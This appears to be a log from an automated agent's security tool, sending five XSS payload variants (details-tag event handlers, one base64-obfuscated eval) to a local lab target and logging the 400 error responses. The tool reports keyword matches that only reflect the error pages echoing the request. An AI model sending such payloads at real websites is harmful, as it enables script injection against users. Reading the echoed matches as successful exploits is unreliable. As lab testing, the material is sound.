# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: iterate_details_500_variants
- **Call ID**: 3EL3oWydouaWCg5nVvxGTaVyOiP

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32787
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=<details open ontoggle=alert`XSS`>
    /page?name=<details open ontoggle="alert('XSS')">
    /page?name=<details open onclick=alert('XSS')>click</details>
    /page?name=<details open onmouseover=alert('XSS')>hover</details>
    /page?name=<details open ontoggle=eval(atob('YWxlcnQoIlhTUyIp'))>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=<details open ontoggle=eval(atob('YWxlcnQoIlhTUyIp'))> -> Status: 0, Size: 0 bytes
[info] [1/5] /page?name=<details open ontoggle=alert`XSS`> -> Status: 0, Size: 0 bytes
[info] [3/5] /page?name=<details open onclick=alert('XSS')>click</details> -> Status: 0, Size: 0 bytes
[info] [4/5] /page?name=<details open onmouseover=alert('XSS')>hover</details> -> Status: 0, Size: 0 bytes
[info] [2/5] /page?name=<details open ontoggle="alert('XSS')"> -> Status: 0, Size: 0 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #1: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1255226860.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=<details open ontoggle=eval(atob('YWxlcnQoIlhTUyIp'))>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;details open ontoggle=eval(atob('YWxlcnQoIlhTUyIp'))&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #1 ---
Path: /page?name=<details open ontoggle=alert`XSS`>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;details open ontoggle=alert`XSS`&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;details open ontoggle=alert`XSS`&gt; HTTP/1.1').
                                                                                        ^~~~                
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #3 ---
Path: /page?name=<details open onclick=alert('XSS')>click</details>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;details open onclick=alert('XSS')&gt;click&lt;/details&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;details open onclick=alert('XSS')&gt;click&lt;/details&gt; HTTP/1.1").
                                                                                        ^~~~                                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #4 ---
Path: /page?name=<details open onmouseover=alert('XSS')>hover</details>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;details open onmouseover=alert('XSS')&gt;hover&lt;/details&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;details open onmouseover=alert('XSS')&gt;hover&lt;/details&gt; HTTP/1.1").
                                                                                            ^~~~                                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #2 ---
Path: /page?name=<details open ontoggle="alert('XSS')">
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;details open ontoggle="alert(\'XSS\')"&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;details open ontoggle="alert(\'XSS\')"&gt; HTTP/1.1').
                                                                                           ^~~~                   
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=<details open ontoggle=eval(atob('...   0        0         
[info] 1      /page?name=<details open ontoggle=alert`XSS`>      0        0         
[info] 3      /page?name=<details open onclick=alert('XSS')...   0        0         
[info] 4      /page?name=<details open onmouseover=alert('X...   0        0         
[info] 2      /page?name=<details open ontoggle="alert('XSS...   0        0         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
